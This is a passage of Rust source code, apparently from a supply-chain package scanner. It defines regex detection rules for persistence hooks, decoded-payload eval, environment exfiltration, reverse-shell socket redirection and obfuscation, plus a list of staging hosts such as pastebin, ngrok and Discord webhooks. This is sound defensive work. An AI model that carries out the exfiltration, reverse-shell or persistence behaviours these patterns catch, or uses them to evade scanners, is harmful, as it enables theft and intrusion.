                r"(\.(bashrc|zshrc|bash_profile|zprofile)\b|/etc/cron|\bcrontab\s+-|LaunchAgents|\.config/autostart|systemctl\s+enable|\bschtasks\b)",
            ),
            // JavaScript
            (
                "Process execution module",
                "process-exec",
                "Medium",
                JS,
                r#"(require\s*\(\s*['"](node:)?child_process['"]\s*\)|from\s+['"](node:)?child_process['"]|[\w$]*child_process(_\d+)?(\.default)?\.(exec|execSync|spawn|spawnSync|execFile|execFileSync|fork)\s*\)?\s*\()"#,
            ),
            (
                "Eval of decoded payload",
                "obfuscation",
                "High",
                JS,
                r"(\beval\s*\(\s*(Buffer\.from|atob|unescape|decodeURIComponent|String\.fromCharCode)|\beval\s*\([^\n]{0,80}(base64|atob\()|new\s+Function\s*\([^\n]{0,80}(base64|atob\(|Buffer\.from)|Function\s*\(\s*atob)",
            ),
            (
                "Decoded payload passed to process execution",
                "obfuscation",
                "High",
                JS,
                r#"\b(exec|execSync|spawn|spawnSync)\s*\)?\s*\(\s*(Buffer\.from\([^)]*,\s*['"](base64|hex)['"]|atob\(|String\.fromCharCode)"#,
            ),
            (
                "Dynamic code evaluation",
                "code-exec",
                "Medium",
                JS,
                r"((^|[^.\w$])eval\s*\(|new\s+Function\s*\(|\bvm\.run(InNewContext|InThisContext|InContext)\s*\()",
            ),
            (
                "Environment sent over the network",
                "exfiltration",
                "High",
                JS,
                r"(process\.env[^\n]{0,200}(https?://|fetch\(|\.post\(|axios|https?\.request|\.send\()|(fetch\(|axios[.(]|https?\.request\(|\.post\()[^\n]{0,200}process\.env)",
            ),
            (
                "Environment dump",
                "exfiltration",
                "Medium",
                JS,
                r"(JSON\.stringify\(\s*process\.env\s*\)|Object\.(keys|entries|values)\(\s*process\.env\s*\))",
            ),
            (
                "Obfuscator identifiers",
                "obfuscation",
                "Medium",
                JS,
                r"\b_0x[0-9a-f]{4,6}\b",
            ),
            (
                "Escaped or char-code string blob",
                "obfuscation",
                "Medium",
                JS,
                r"((\\x[0-9a-fA-F]{2}){12,}|fromCharCode\(\s*(\d+\s*,\s*){10,})",
            ),
            // Python
            (
                "Process execution",
                "process-exec",
                "Medium",
                PY,
                r"\b(subprocess\.(call|run|Popen|check_output|check_call|getoutput)|os\.(system|popen|execl|execv|execlp|execvp)|pty\.spawn|commands\.getoutput|asyncio\.create_subprocess_(exec|shell))\s*\(",
            ),
            (
                "Exec of decoded payload",
                "obfuscation",
                "High",
                PY,
                r"(\b(exec|eval)\s*\(\s*(base64\.|zlib\.|codecs\.|marshal\.|bytes\.fromhex|binascii\.|bz2\.|lzma\.|__import__\()|\b(exec|eval)\s*\([^\n]{0,120}(b64decode|decompress|marshal\.loads|unhexlify|fromhex))",
            ),
            (
                "Decoded payload passed to process execution",
                "obfuscation",
                "High",
                PY,
                r#"\b(os\.(system|popen)|__import__\(\s*['"]os['"]\s*\)\.(system|popen)|subprocess\.\w+)\s*\([^\n]{0,80}(b64decode|bytes\.fromhex|unhexlify|codecs\.decode)"#,
            ),
            (
                "Dynamic code execution",
                "code-exec",
                "Medium",
                PY,
                r"((^|[^.\w])(exec|eval)\s*\()",
            ),
            (
                "Dynamic import of an encoding module",
                "obfuscation",
                "Medium",
                PY,
                r#"__import__\(\s*['"](base64|zlib|marshal|codecs)['"]\s*\)"#,
            ),
            (
                "Environment sent over the network",
                "exfiltration",
                "High",
                PY,
                r"((os\.environ|os\.getenv)[^\n]{0,200}(requests\.|urlopen|urllib|httpx|http\.client|socket)|(requests\.(post|get|put)|urlopen|urllib\.request\.\w+|httpx\.\w+)\([^\n]{0,200}os\.environ)",
            ),
            (
                "Environment dump",
                "exfiltration",
                "Medium",
                PY,
                r"json\.dumps\(\s*(dict\()?os\.environ",
            ),
            (
                "Socket redirected to stdio",
                "backdoor",
                "Critical",
                PY,
                r"dup2\(\s*(s|c|sock\w*|conn\w*|client\w*|\w*socket\w*|\w*\.sock\w*)\.fileno\(\)\s*,\s*([012]\b|sys\.std)",
            ),
            (
                "Char-code string assembly",
                "obfuscation",
                "Medium",
                PY,
                r"((chr\(\d+\)\s*\+\s*){4,}|(\\x[0-9a-fA-F]{2}){12,})",
            ),
        ];
        table
            .iter()
            .map(|&(name, category, severity, langs, pattern)| Rule {
                name,
                category,
                severity,
                langs,
                regex: Regex::new(pattern).expect("package scan rule compiles"),
            })
            .collect()
    })
}

fn url_regex() -> &'static Regex {
    static URL: OnceLock<Regex> = OnceLock::new();
    URL.get_or_init(|| Regex::new(r#"https?://[^\s"'<>)\\`]+"#).expect("url regex"))
}

/// URLs on hosts commonly used to stage or receive data.
pub fn is_suspicious_url(url: &str) -> bool {
    const HOSTS: &[&str] = &[
        "pastebin.com",
        "transfer.sh",
        "file.io",
        "temp.sh",
        "ngrok.io",
        "webhook.site",
        "discord.com/api/webhooks",
        "discordapp.com/api/webhooks",
        "api.telegram.org/bot",
        "hooks.slack.com/services",
        "interact.sh",
    ];
    HOSTS.iter().any(|host| url.contains(host))
}

/// Language of a file by name, when the scanner reads it.
pub fn language_of(path: &str) -> Option<Lang> {
    let lower = path.to_ascii_lowercase();
    let ext = lower.rsplit('.').next().unwrap_or("");
    match ext {
        "js" | "mjs" | "cjs" | "jsx" | "ts" | "tsx" | "mts" | "cts" => Some(Lang::Js),
        "py" | "pyw" | "pth" => Some(Lang::Python),
        "sh" | "bash" | "zsh" | "cmd" | "bat" | "ps1" => Some(Lang::Shell),
        _ => None,
    }
}

/// Shannon entropy of `bytes`, 0 to 8.
pub fn shannon_entropy(bytes: &[u8]) -> f32 {
    if bytes.is_empty() {
        return 0.0;
    }
    let mut counts = [0usize; 256];
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let entropy: f64 = counts
        .iter()
        .filter(|&&c| c > 0)
        .map(|&c| {
            let p = c as f64 / len;
            -p * p.log2()
        })
        .sum();
    entropy as f32
}

fn evidence_window(line: &str, start: usize, end: usize) -> String {
    const SIDE: usize = 50;
    let mut from = start.saturating_sub(SIDE);
    while from > 0 && !line.is_char_boundary(from) {
        from -= 1;
    }
    let mut to = (end + SIDE).min(line.len());
    while to < line.len() && !line.is_char_boundary(to) {
        to += 1;
    }
    let mut text: String = line[from..to].trim().chars().take(160).collect();
    if from > 0 {
        text.insert(0, '…');
    }
    if to < line.len() {
        text.push('…');
    }
    text
}

fn import_regex() -> &'static Regex {
    static IMPORT: OnceLock<Regex> = OnceLock::new();
    IMPORT.get_or_init(|| {
        Regex::new(r"^\s*(?:from\s+([A-Za-z_][\w]*)[\w.]*\s+import|import\s+([A-Za-z_][\w., ]*))")
            .expect("import regex")
    })
}

/// Split source text into lines the way the language does: JavaScript ends a
/// line at LF, CRLF, a lone CR, U+2028 and U+2029; Python and shell at LF, CRLF
/// and a lone CR (shell does not, but reading more lines only finds more). A
/// `//` or `#` comment ends at any of them, and the text after is code.
fn source_lines(text: &str, lang: Lang) -> Vec<&str> {
    let bytes = text.as_bytes();
    let mut out = Vec::new();
    let mut start = 0;
    let mut i = 0;
    while i < bytes.len() {
        match bytes[i] {
            b'\n' => {
                out.push(&text[start..i]);
                i += 1;
                start = i;
            }
            b'\r' => {
                out.push(&text[start..i]);
                i += 1;
                if bytes.get(i) == Some(&b'\n') {
                    i += 1;
                }
                start = i;
            }
            0xE2 if lang == Lang::Js
                && matches!(bytes.get(i + 1..i + 3), Some([0x80, 0xA8 | 0xA9])) =>
            {
                out.push(&text[start..i]);
                i += 3;
                start = i;
            }
            _ => i += 1,
        }
    }
    if start < bytes.len() {
        out.push(&text[start..]);
    }
    out
}

/// True when one of the first two lines of a Python file declares a source
/// encoding other than the ordinary ones (PEP 263), such as `unicode_escape`,
/// which makes the interpreter read `\u000a` inside a comment as a newline.
fn declares_exotic_encoding(text: &str) -> bool {
    text.lines().take(2).any(|line| {
        let line = line.trim_start();
        if !line.starts_with('#') {
            return false;
        }
        // PEP 263: the first `coding` that is followed at once by `:` or `=`.
        let Some(rest) = line.match_indices("coding").find_map(|(at, _)| {
            let after = &line[at + 6..];
            after
                .strip_prefix([':', '='])
                .map(|r| r.trim_start_matches([' ', '\t']))
        }) else {
            return false;
        };
        let name: String = rest
            .chars()
            .take_while(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
            .collect::<String>()
            .to_ascii_lowercase()
            .replace('_', "-");
        !name.is_empty()
            && !matches!(
                name.as_str(),
                "utf-8" | "utf8" | "ascii" | "us-ascii" | "latin-1" | "latin1" | "iso-8859-1"
            )
    })
}

/// Scan one source file.
pub fn scan_source(lang: Lang, path: &str, bytes: &[u8]) -> FileScan {
    let text = String::from_utf8_lossy(bytes);
    let basename = path.rsplit('/').next().unwrap_or(path);
    let is_setup = basename == "setup.py";
    let is_pth = path.ends_with(".pth");
    let mut scan = FileScan {
        entropy: shannon_entropy(bytes),
        ..FileScan::default()
    };
    // Declaration files hold no executable code in normal use, but Node runs
    // whatever a `require('./types.d.ts')` loads, so they are scanned with the
    // High and Critical rules; only the noisy Medium rules are left out.
    let declaration = lang == Lang::Js && is_declaration_file(path);
    let mut tracker = CommentTracker::new(lang);
    tracker.no_doc = lang == Lang::Python && text.contains("__doc__");
    let mut per_rule: HashMap<&'static str, usize> = HashMap::new();
    let mut imports: BTreeSet<String> = BTreeSet::new();
    let applicable: Vec<&Rule> = rules()
        .iter()
        .filter(|rule| rule.langs.contains(&lang))
        .collect();
    let mut obfuscation_hits = 0usize;
    let mut max_line = 0usize;
    // Findings on lines that look like comments, kept apart so documentation
    // cannot use up the caps meant for code.
    let mut comment_scan = FileScan::default();
    let mut comment_per_rule: HashMap<&'static str, usize> = HashMap::new();
    // A Python file that declares an exotic source encoding (`unicode_escape`)
    // can turn the text of a comment into code: no line is trusted as comment.
    let distrust_comments = lang == Lang::Python && declares_exotic_encoding(&text);
    // Lines that are code, and the first read of a credential file, for the
    // whole-file checks that follow the line loop.
    let mut code_lines: Vec<(usize, &str)> = Vec::new();
    let mut credential_read: Option<(usize, &str)> = None;

    for (index, line) in source_lines(&text, lang).into_iter().enumerate() {
        let number = index + 1;
        max_line = max_line.max(line.len());
        if lang == Lang::Python {
            if let Some(caps) = import_regex().captures(line) {
                if let Some(module) = caps.get(1) {
                    imports.insert(module.as_str().to_string());
                } else if let Some(list) = caps.get(2) {
                    for part in list.as_str().split(',') {
                        let top = part.trim().split([' ', '.']).next().unwrap_or("");
                        if !top.is_empty() {
                            imports.insert(top.to_string());
                        }
                    }
                }
            }
        }
        let trimmed = line.trim_start();
        let comment = tracker.line_is_comment(line) && !distrust_comments;
        if !comment {
            code_lines.push((number, line));
        }
        if is_pth && trimmed.starts_with("import ") {
            push_finding(
                &mut scan,
                &mut per_rule,
                "Executable .pth line",
                "persistence",
                "High",
                path,
                number,
                line,
                0,
                line.len(),
                false,
            );
        }
        if is_setup {
            if let Some(m) = setup_network_regex().find(line) {
                if !comment {
                    push_finding(
                        &mut scan,
                        &mut per_rule,
                        "Network access in setup.py",
                        "network",
                        "Medium",
                        path,
                        number,
                        line,
                        m.start(),
                        m.end(),
                        false,
                    );
                }
            }
        }
        for rule in &applicable {
            // Critical rules read every line. Comment context only lowers such a
            // finding by one step: what the tracker takes for a comment is a guess
            // the runtime may not share. The other rules skip comment lines.
            let severity = if comment {
                match rule.severity {
                    "Critical" => "High",
                    _ => continue,
                }
            } else {
                rule.severity
            };
            if declaration && !matches!(rule.severity, "Critical" | "High") {
                continue;
            }
            if let Some(m) = rule.regex.find(line) {
                if !match_is_credible(rule, line, m.as_str()) {
                    continue;
                }
                if rule.category == "obfuscation" && !comment {
                    obfuscation_hits += 1;
                }
                if rule.category == "credential-theft"
                    && !comment
                    && credential_read.is_none()
                    && access_context_regex().is_match(line)
                {
                    credential_read = Some((number, line));
                }
                let (target, counts) = if comment {
                    (&mut comment_scan, &mut comment_per_rule)
                } else {
                    (&mut scan, &mut per_rule)
                };
                push_finding(
                    target,
                    counts,
                    rule.name,
                    rule.category,
                    severity,
                    path,
                    number,
                    line,
                    m.start(),
                    m.end(),
                    comment,
                );
            }
        }
        if line.contains("http") {
            for m in url_regex().find_iter(line).take(5) {
                let url = m.as_str();
                if is_suspicious_url(url) && scan.suspicious_urls.len() < 20 {
                    scan.suspicious_urls.push((url.to_string(), number));
                }
            }
        }
    }

    if lang != Lang::Shell {
        correlate_file(
            lang,
            is_setup,
            path,
            &code_lines,
            credential_read,
            &mut scan,
            &mut per_rule,
        );
    }

    let mut score = 0.35 * (obfuscation_hits.min(3) as f32);
    if scan.entropy > 5.9 && bytes.len() > 2048 {
        score += 0.3;
    }
    if max_line > 20_000 && scan.entropy > 5.5 {
        score += 0.2;
    }
    scan.obfuscation_score = score.min(1.0);
    for mut finding in comment_scan.findings {
        if scan.findings.len() >= MAX_PER_FILE {
            break;
        }
        finding.evidence = format!("(in a comment or docstring) {}", finding.evidence);
        scan.findings.push(finding);
    }
    scan.imports = imports.into_iter().take(40).collect();
    scan
}

/// Block comments longer than this many lines are scanned as code: an
/// unterminated `/*` (or one inside a string) must not silence a whole file.
const MAX_BLOCK_COMMENT_LINES: usize = 400;

/// Which lines of a file are only comment. A comment opener counts only where the
/// language would read it as one: not inside a string, a template literal, a
/// triple-quoted string or a regular expression, which may span lines. A line
/// that starts inside such a string is code. A line whose comment is followed by
/// code (`/**/ eval(...)`) is code too: the code after the comment runs.
struct CommentTracker {
    lang: Lang,
    /// JavaScript: inside `/* ... */`, and for how many lines.
    in_block: bool,
    block_lines: usize,
    /// JavaScript: open template literals; each entry is the brace depth of the
    /// `${ ... }` being read inside it, or `None` while in the literal's text.
    templates: Vec<Option<usize>>,
    /// JavaScript: last significant byte, to tell a regex from a division.
    prev: u8,
    /// Python: the open triple quote. Shell: the open quote (single or double).
    quote: Option<(u8, bool)>,
    /// JavaScript: a block comment that opened after code on its line. A regex
    /// literal read as a division looks exactly like that, so its lines count as
    /// code: a real comment of that shape is rare, a faked one hides a payload.
    block_untrusted: bool,
    /// JavaScript: a quoted string that continues on the next line (backslash at
    /// the end of the line).
    string_cont: Option<u8>,
    /// Python and shell: the previous line ended in a backslash.
    joined: bool,
    /// Python: the open triple-quoted string started a statement of its own (a
    /// docstring), so its lines are documentation, not code.
    doc: bool,
    /// Python: the file runs its own docstring (`__doc__`): none counts as one.
    no_doc: bool,
    /// Python: a line of code was seen, and whether the last one ended in `:`.
    seen_code: bool,
    last_colon: bool,
    /// Python: open brackets, to tell a statement start from a continuation.
    depth: usize,
    /// JavaScript: the tracker had to guess (a regex with no closing slash, a
    /// string that does not close). Past a guess nothing is trusted as comment:
    /// the guess may have swallowed a template literal or a quote, and the
    /// runtime would read the next lines differently.
    uncertain: bool,
}

impl CommentTracker {
    fn new(lang: Lang) -> Self {
        Self {
            lang,
            in_block: false,
            block_lines: 0,
            templates: Vec::new(),
            prev: b'(',
            quote: None,
            block_untrusted: false,
            string_cont: None,
            joined: false,
            doc: false,
            depth: 0,
            uncertain: false,
            no_doc: false,
            seen_code: false,
            last_colon: false,
        }
    }

    fn line_is_comment(&mut self, line: &str) -> bool {
        match self.lang {
            Lang::Js => self.js_line(line),
            Lang::Python => self.hash_line(line, true),
            Lang::Shell => self.hash_line(line, false),
        }
    }

    /// Python (triple quotes can span lines) and shell (single and double quotes
    /// can span lines).
    fn hash_line(&mut self, line: &str, python: bool) -> bool {
        let bytes = line.as_bytes();
        // A line joined to the one before by a backslash is not a comment line.
        let mut code = (self.quote.is_some() && !self.doc) || self.joined;
        let mut last_sig = 0u8;
        let mut i = 0;
        while i < bytes.len() {
            if let Some((q, triple)) = self.quote {
                match bytes[i] {
                    b'\\' if q == b'"' || python => i += 2,
                    b if b == q => {
                        if triple {
                            if bytes[i..].starts_with(&[q, q, q]) {
                                self.quote = None;
                                self.doc = false;
                                i += 3;
                            } else {
                                i += 1;
                            }
                        } else {
                            self.quote = None;
                            i += 1;
                        }
                    }
                    _ => i += 1,
                }
                continue;
            }
            match bytes[i] {
                b' ' | b'\t' | b'\r' | 0x0c => i += 1,
                b'#' if python || i == 0 || matches!(bytes[i - 1], b' ' | b'\t' | b';') => break,
                b'\\' => {
                    code = true;
                    i += 2;
                }
                q @ (b'"' | b'\'') => {
                    let triple = python && bytes[i..].starts_with(&[q, q, q]);
                    // A triple-quoted string that starts a statement is a docstring.
                    // Only the first statement of the file or one right after a line
                    // ending in `:` is: anything else may be a string the code uses.
                    self.doc = triple
                        && !code
                        && self.depth == 0
                        && !self.no_doc
                        && (!self.seen_code || self.last_colon);
                    if self.doc {
                        self.seen_code = true;
                        self.last_colon = false;
                    } else {
                        code = true;
                        last_sig = q;
                    }
                    self.quote = Some((q, triple));
                    i += if triple { 3 } else { 1 };
                }
                b => {
                    code = true;
                    last_sig = b;
                    match b {
                        b'(' | b'[' | b'{' => self.depth += 1,
                        b')' | b']' | b'}' => self.depth = self.depth.saturating_sub(1),
                        _ => {}
                    }
                    i += 1;
                }
            }
        }
        if code {
            self.seen_code = true;
            self.last_colon = last_sig == b':';
        }
        let continued = ends_with_backslash(bytes);
        // A Python string ends with its line unless the line is continued.
        if python && !continued && matches!(self.quote, Some((_, false))) {
            self.quote = None;
        }
        self.joined = continued && self.quote.is_none();
        !code
    }

    fn js_line(&mut self, line: &str) -> bool {
        let bytes = line.as_bytes();
        let mut code = self.uncertain || matches!(self.templates.last(), Some(None));
        let mut i = 0;
        if let Some(q) = self.string_cont.take() {
            // The rest of a string continued from the line before.
            code = true;
            match string_end_on_line(bytes, 0, q) {
                Some(end) => {
                    i = end;
                    self.prev = b'a';
                }
                None => {
                    if ends_with_backslash(bytes) {
                        self.string_cont = Some(q);
                    }
                    return false;
                }
            }
        }
        while i < bytes.len() {
            if self.in_block {
                if let Some(at) = line[i..].find("*/") {
                    i += at + 2;
                    self.in_block = false;
                    self.block_lines = 0;
                    continue;
                }
                self.block_lines += 1;
                if self.block_untrusted {
                    code = true;
                }
                // Past the cap the text counts as code, but the block stays open.
                if self.block_lines > MAX_BLOCK_COMMENT_LINES {
                    code = true;
                }
                return !code;
            }
            if matches!(self.templates.last(), Some(None)) {
                code = true;
                match bytes[i] {
                    b'\\' => i += 2,
                    b'`' => {
                        self.templates.pop();
                        self.prev = b'`';
                        i += 1;
                    }
                    b'$' if bytes.get(i + 1) == Some(&b'{') => {
                        if let Some(top) = self.templates.last_mut() {
                            *top = Some(0);
                        }
                        self.prev = b'(';
                        i += 2;
                    }
                    _ => i += 1,
                }
                continue;
            }
            let c = bytes[i];
            match c {
                b' ' | b'\t' | b'\r' => i += 1,
                b'/' if bytes.get(i + 1) == Some(&b'*') => {
                    self.block_untrusted = code;
                    self.in_block = true;
                    self.block_lines = 0;
                    i += 2;
                }
                b'/' if bytes.get(i + 1) == Some(&b'/') => break,
                b'/' if matches!(
                    self.prev,
                    b'(' | b','
                        | b'='
                        | b':'
                        | b'['
                        | b'!'
                        | b'&'
                        | b'|'
                        | b'?'
                        | b'{'
                        | b'}'
                        | b';'
                        | b'+'
                        | b'-'
                        | b'*'
                        | b'%'
                        | b'<'
                        | b'>'
                        | b'~'
                        | b'^'
                ) =>
                {
                    // A regular expression literal: skip to its closing slash.
                    code = true;
                    let open = i;
                    i += 1;
                    let mut class = false;
                    let mut closed = false;
                    while i < bytes.len() {
                        match bytes[i] {
                            b'\\' => i += 1,
                            b'[' => class = true,
                            b']' => class = false,
                            b'/' if !class => {
                                i += 1;
                                closed = true;
                                break;
                            }
                            _ => {}
                        }
                        i += 1;
                    }
                    if closed {
                        // After `}` or a sign the slash may be a division
                        // (`a++ / 2`) and the "regex" a span of code.
                        if matches!(self.prev, b'}' | b'+' | b'-') {
                            self.uncertain = true;
                        }
                        self.prev = b'a';
                    } else {
                        // A regex does not span lines: this was a division. Read
                        // the rest of the line again as code, and trust no later
                        // comment.
                        self.uncertain = true;
                        i = open + 1;
                        self.prev = b'/';
                    }
                }
                b'"' | b'\'' => {
                    code = true;
                    i += 1;
                    while i < bytes.len() && bytes[i] != c {
                        i += if bytes[i] == b'\\' { 2 } else { 1 };
                    }
                    if i >= bytes.len() {
                        if ends_with_backslash(bytes) {
                            self.string_cont = Some(c);
                        } else {
                            // Not closed on its line: a syntax error, or a quote
                            // that was not one. Either way nothing after is trusted.
                            self.uncertain = true;
                        }
                    }
                    i += 1;
                    self.prev = b'a';
                }
                b'`' => {
                    code = true;
                    self.templates.push(None);
                    i += 1;
                }
                b'{' | b'}' => {
                    code = true;
                    match (c, self.templates.last_mut()) {
                        (b'{', Some(Some(depth))) => *depth += 1,
                        (b'}', Some(Some(0))) => {
                            // The end of `${ ... }`: back to the literal's text.
                            if let Some(top) = self.templates.last_mut() {
                                *top = None;
                            }
                        }
                        (b'}', Some(Some(depth))) => *depth -= 1,
                        _ => {}
                    }
                    self.prev = c;
                    i += 1;
                }
                _ => {
                    code = true;
                    // A division after `)`, `]`, an identifier or a number is a
                    // guess; with a slash, quote or backtick after it the pair
                    // could be read the other way round.
                    if c == b'/'
                        && bytes[i + 1..]
                            .iter()
                            .any(|b| matches!(b, b'/' | b'\'' | b'"' | b'`'))
                    {
                        self.uncertain = true;
                    }
                    self.prev = c;
                    i += 1;
                }
            }
        }
        !code
    }
}

/// True when the line ends in an odd number of backslashes (a continuation).
fn ends_with_backslash(bytes: &[u8]) -> bool {
    let mut end = bytes.len();
    while end > 0 && bytes[end - 1] == b'\r' {
        end -= 1;
    }
    bytes[..end]
        .iter()
        .rev()
        .take_while(|&&b| b == b'\\')
        .count()
        % 2
        == 1
}

/// Index just past the closing `quote` of a single-line Python string whose
/// body starts at `from`, or `None` when the line ends first.
fn string_end_on_line(bytes: &[u8], from: usize, quote: u8) -> Option<usize> {
    let mut i = from;
    while i < bytes.len() {
        match bytes[i] {
            b'\\' => i += 2,
            b if b == quote => return Some(i + 1),
            _ => i += 1,
        }
    }
    None
}

/// `.d.ts`, `.d.mts` and `.d.cts` files.
fn is_declaration_file(path: &str) -> bool {
    let lower = path.to_ascii_lowercase();
    lower.ends_with(".d.ts") || lower.ends_with(".d.mts") || lower.ends_with(".d.cts")
}

fn write_context_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(>>?\s*[~$\w/."']|writeFile|appendFile|createWriteStream|\bopen\(|\becho\b|\btee\b|\bcp\b|\bln\s+-s|\bsed\s+-i|\.write\(|write_text|\bcrontab\b|\bsystemctl\b|\bschtasks\b|launchctl)"#,
        )
        .expect("write context regex")
    })
}

fn access_context_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r"(readFile|createReadStream|\bopen\(|read_text|read_bytes|\bcat\s|\bcp\s|\bscp\s|\btar\s|\bzip\b|\bcurl\b|\bwget\b|homedir|expanduser|\$HOME|~/|path\.join|os\.path\.join|\bPath\(|copyFile|shutil\.)",
        )
        .expect("access context regex")
    })
}

/// Second look at a rule match. Names that only appear in a lookup table (a
/// lexer's file-name list) or an environment read that is only `NODE_ENV` are
/// not what the rule is about.
fn match_is_credible(rule: &Rule, line: &str, _matched: &str) -> bool {
    match rule.category {
        "persistence" => write_context_regex().is_match(line),
        "credential-theft" if rule.severity == "High" => access_context_regex().is_match(line),
        "exfiltration" if rule.name == "Environment sent over the network" => {
            // One named variable (a base URL, a token, a proxy) is
            // configuration; the rule needs the whole environment.
            if rule.langs == PY {
                holds_whole_python_environment(line)
            } else {
                holds_whole_js_environment(line)
            }
        }
        _ => true,
    }
}

/// `process.env` that is not followed by a property access or an index.
fn holds_whole_js_environment(line: &str) -> bool {
    line.match_indices("process.env").any(|(i, m)| {
        let rest = line[i + m.len()..].trim_start();
        if rest.starts_with("?.") || (rest.starts_with('.') && !rest.starts_with("...")) {
            return false;
        }
        // `process.environment` and the like are other names.
        !rest.starts_with('[')
            && !line[i + m.len()..]
                .chars()
                .next()
                .is_some_and(|c| c.is_alphanumeric() || c == '_' || c == '$')
    })
}

/// `os.environ` that is not indexed or read with `.get`; `dict(os.environ)`,
/// `.copy()` and `.items()` hold all of it.
fn holds_whole_python_environment(line: &str) -> bool {
    line.match_indices("os.environ").any(|(i, m)| {
        let rest = &line[i + m.len()..];
        if rest
            .chars()
            .next()
            .is_some_and(|c| c.is_alphanumeric() || c == '_')
        {
            return false;
        }
        let rest = rest.trim_start();
        !(rest.starts_with('[')
            || rest.starts_with(".get(")
            || rest.starts_with(".get (")
            || rest.starts_with(".pop(")
            || rest.starts_with(".setdefault("))
    })
}

/// Regexes for the whole-file checks of one language.
struct FlowRegexes {
    /// A network fetch.
    fetch: Regex,
    /// Something is written to disk.
    write: Regex,
    /// A child process is started with a variable or built-up command.
    exec: Regex,
    /// Any child process start (judged only in `setup.py`).
    exec_loose: Regex,
    /// Code is evaluated from a variable.
    eval: Regex,
    /// A request body is sent, not only a URL fetched.
    send: Regex,
    /// The whole environment is put in a value (not one variable read).
    env_whole: Regex,
    /// The line also builds a payload or message from it.
    env_sink: Regex,
    /// The environment is handed to a child process (`env=os.environ`).
    env_child: Regex,
}

fn flow_regexes(lang: Lang) -> &'static FlowRegexes {
    static JS_FLOW: OnceLock<FlowRegexes> = OnceLock::new();
    static PY_FLOW: OnceLock<FlowRegexes> = OnceLock::new();
    let build = |fetch: &str,
                 write: &str,
                 exec: &str,
                 exec_loose: &str,
                 eval: &str,
                 send: &str,
                 env_whole: &str,
                 env_sink: &str,
                 env_child: &str| FlowRegexes {
        fetch: Regex::new(fetch).expect("flow regex"),
        write: Regex::new(write).expect("flow regex"),
        exec: Regex::new(exec).expect("flow regex"),
        exec_loose: Regex::new(exec_loose).expect("flow regex"),
        eval: Regex::new(eval).expect("flow regex"),
        send: Regex::new(send).expect("flow regex"),
        env_whole: Regex::new(env_whole).expect("flow regex"),
        env_sink: Regex::new(env_sink).expect("flow regex"),
        env_child: Regex::new(env_child).expect("flow regex"),
    };
    if lang == Lang::Python {
        PY_FLOW.get_or_init(|| {
            build(
                r"(\burlretrieve\(|\burlopen\(|\brequests\.(get|post|put|request)\(|\bhttpx\.\w+\(|\bhttp\.client\b|\burllib3\b|\bwget\.download\(|\burllib\.request\.\w+\(|\baiohttp\.(ClientSession|request)\b|\bClientSession\s*\()",
                r#"(\burlretrieve\(\s*[^,)]+,|\bopen\([^)]*,\s*['"][wa][b+]*['"]|\.write_bytes\(|\.write_text\(|\bcopyfileobj\(|\bwget\.download\(|\bos\.write\()"#,
                r#"((subprocess\.\w+|os\.(system|popen|exec\w+|spawn\w+)|pty\.spawn|asyncio\.create_subprocess_(exec|shell))\s*\(\s*(\[\s*)?(['"]|[A-Za-z_][\w.]*\s*[,)\](]|f['"]|[^)\n]*(\+|%\s|\.format\()))"#,
                r"((subprocess\.\w+|os\.(system|popen|exec\w+|spawn\w+)|pty\.spawn|asyncio\.create_subprocess_(exec|shell))\s*\()",
                r"((^|[^.\w])(exec|eval)\s*\([^\n]*(\.text\b|\.content\b|\.read\(\)))",
                r"(\brequests\.(post|put|patch)\(|\bhttpx\.(post|put|patch)\(|[(,]\s*(data|json|files)\s*=|\.sendall?\(|\bsmtplib\b|\bftplib\b|\burlopen\([^)]*,)",
                r"(os\.environ(\s*[,)\]}]|\s*$)|dict\(os\.environ\)|os\.environ\.(copy|items)\(\))",
                r"(json|data|dumps|post|b64|base64|encode)",
                r"(\benv\s*=|\bstr\()",
            )
        })
    } else {
        JS_FLOW.get_or_init(|| {
            build(
                r#"([\w$]*(https?|http2)(_\d+)?(\.default)?\s*\.\s*(get|request)\s*\(|\(\s*0\s*,\s*[\w$.]*(https?|http2)(_\d+)?(\.default)?\s*\.\s*(get|request)\s*\)\s*\(|['"]\)\s*\.\s*(get|request)\s*\(|(^|[^.\w$])fetch\s*\(|\baxios\b|\bgot\s*[.(]|\bnode-fetch\b|\bsuperagent\b|\bneedle\s*[.(])"#,
                r"\b(writeFile(Sync)?|appendFile(Sync)?|createWriteStream|copyFile(Sync)?)\s*\)?\s*\(",
                r#"((^|[^.\w$])(exec|execSync|execFile|execFileSync|spawn|spawnSync|fork)|([\w$]*(child_process|childProcess)(_\d+)?(\.default)?|\bcp)\s*\.\s*(exec|execSync|execFile|execFileSync|spawn|spawnSync|fork)|\(\s*0\s*,\s*[\w$.]*\.(exec|execSync|execFile|execFileSync|spawn|spawnSync|fork)\s*\))\s*\(\s*(['"`]|[A-Za-z_$][\w$.]*\s*[,)(]|[^)\n]*(\+|\$\{))"#,
                r"(^|[^.\w$])(exec|execSync|execFile|execFileSync|spawn|spawnSync)\s*\(",
                r"((^|[^.\w$])(eval\s*\(|new\s+Function\s*\()\s*[A-Za-z_$]|\bvm\.run\w+\s*\(\s*[A-Za-z_$])",
                r#"(\.(post|put|patch)\s*\(|method\s*:\s*['"](POST|PUT|PATCH)['"]|\breq(uest)?\.(write|end)\s*\(\s*[^)\s]|\.send\s*\(|\bbody\s*:|\bform\s*:)"#,
                r"process\.env(\s*[,})\]]|\s*$)",
                r"(JSON\.stringify|base64|btoa|\.write\(|\.send\(|body\s*:|data\s*:|querystring|Object\.entries)",
                r"(\benv\s*:|\bObject\.assign\b|\bspawn\w*\(|\bexec\w*\()",
            )
        })
    }
}

/// Checks that need the whole file: a download that is written to disk and run,
/// or passed to code evaluation, and a credential file or the environment that
/// reaches a network send. One rule per line cannot see these; the Node and
/// Python APIs spread them over several statements.
fn correlate_file(
    lang: Lang,
    is_setup: bool,
    path: &str,
    code: &[(usize, &str)],
    credential_read: Option<(usize, &str)>,
    scan: &mut FileScan,
    per_rule: &mut HashMap<&'static str, usize>,
) {
    let flow = flow_regexes(lang);
    // Ordinary network code, build tools and bundles hold a fetch, a file write
    // and a child process far apart. Only statements that are close together, in
    // the order of an attack, count; a line too long to be hand-written (a
    // minified bundle) is not judged here.
